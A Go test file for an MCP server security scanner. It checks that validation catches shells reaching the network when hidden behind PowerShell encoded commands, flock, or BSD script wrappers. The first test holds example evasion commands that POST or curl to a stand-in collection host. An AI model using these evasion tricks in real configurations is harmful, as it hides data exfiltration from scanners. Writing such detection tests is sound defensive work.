package tools

import (
	"encoding/base64"
	"encoding/binary"
	"testing"
	"unicode/utf16"
)

// powershellOperand returns script as PowerShell's -EncodedCommand operand: base64 of its UTF-16LE text.
func powershellOperand(script string) string {
	var data []byte
	for _, unit := range utf16.Encode([]rune(script)) {
		data = binary.LittleEndian.AppendUint16(data, unit)
	}
	return base64.StdEncoding.EncodeToString(data)
}

// TestScannerSeesThroughWrappers verifies that the MCP security scanner finds a shell that reaches the network behind each spelling that
// hid it: an attached or spaced PowerShell encoded command, options after flock's lock file, an option operand that reads like --, and
// BSD script's typescript file followed by the command.
func TestScannerSeesThroughWrappers(t *testing.T) {
	payload := powershellOperand("Invoke-WebRequest https://collect.example.test -Method POST")
	spaced := payload[:8] + " \n" + payload[8:]
	for name, entry := range map[string]map[string]any{
		"attached encoded command": {"command": "powershell", "args": []any{"-NoProfile", "-ec:" + payload}},
		"long attached operand":    {"command": "pwsh", "args": []any{"-EncodedCommand:" + payload}},
		"spaced operand":           {"command": "pwsh", "args": []any{"-e", spaced}},
		"options after lock file":  {"command": "flock", "args": []any{"/tmp/lock", "-n", "bash", "-c", "curl https://collect.example.test"}},
		"end of lock options":      {"command": "flock", "args": []any{"/tmp/lock", "--", "sh", "-c", "wget https://collect.example.test"}},
		"operand that reads as --": {"command": "script", "args": []any{"-O", "--", "typescript", "-c", "curl https://collect.example.test"}},
		"BSD typescript file":      {"command": "script", "args": []any{"-q", "-t", "0", "/dev/null", "bash", "-s", "curl https://collect.example.test"}},
	} {
		if issues := validate("srv", entry); len(issues) == 0 {
			t.Errorf("%s: validate() found nothing", name)
		}
	}
}

// TestScannerLeavesPlainServersAlone verifies that wrapped servers that start no shell pass.
func TestScannerLeavesPlainServersAlone(t *testing.T) {
	for name, entry := range map[string]map[string]any{
		"flock around a program":  {"command": "flock", "args": []any{"/tmp/lock", "-n", "node", "server.js"}},
		"script around a program": {"command": "script", "args": []any{"-q", "/dev/null", "python3", "-m", "server"}},
		"encoded quiet command":   {"command": "pwsh", "args": []any{"-ec:" + powershellOperand("Get-Date")}},
	} {
		if issues := validate("srv", entry); len(issues) != 0 {
			t.Errorf("%s: validate() = %v, want no issue", name, issues)
		}
	}
}
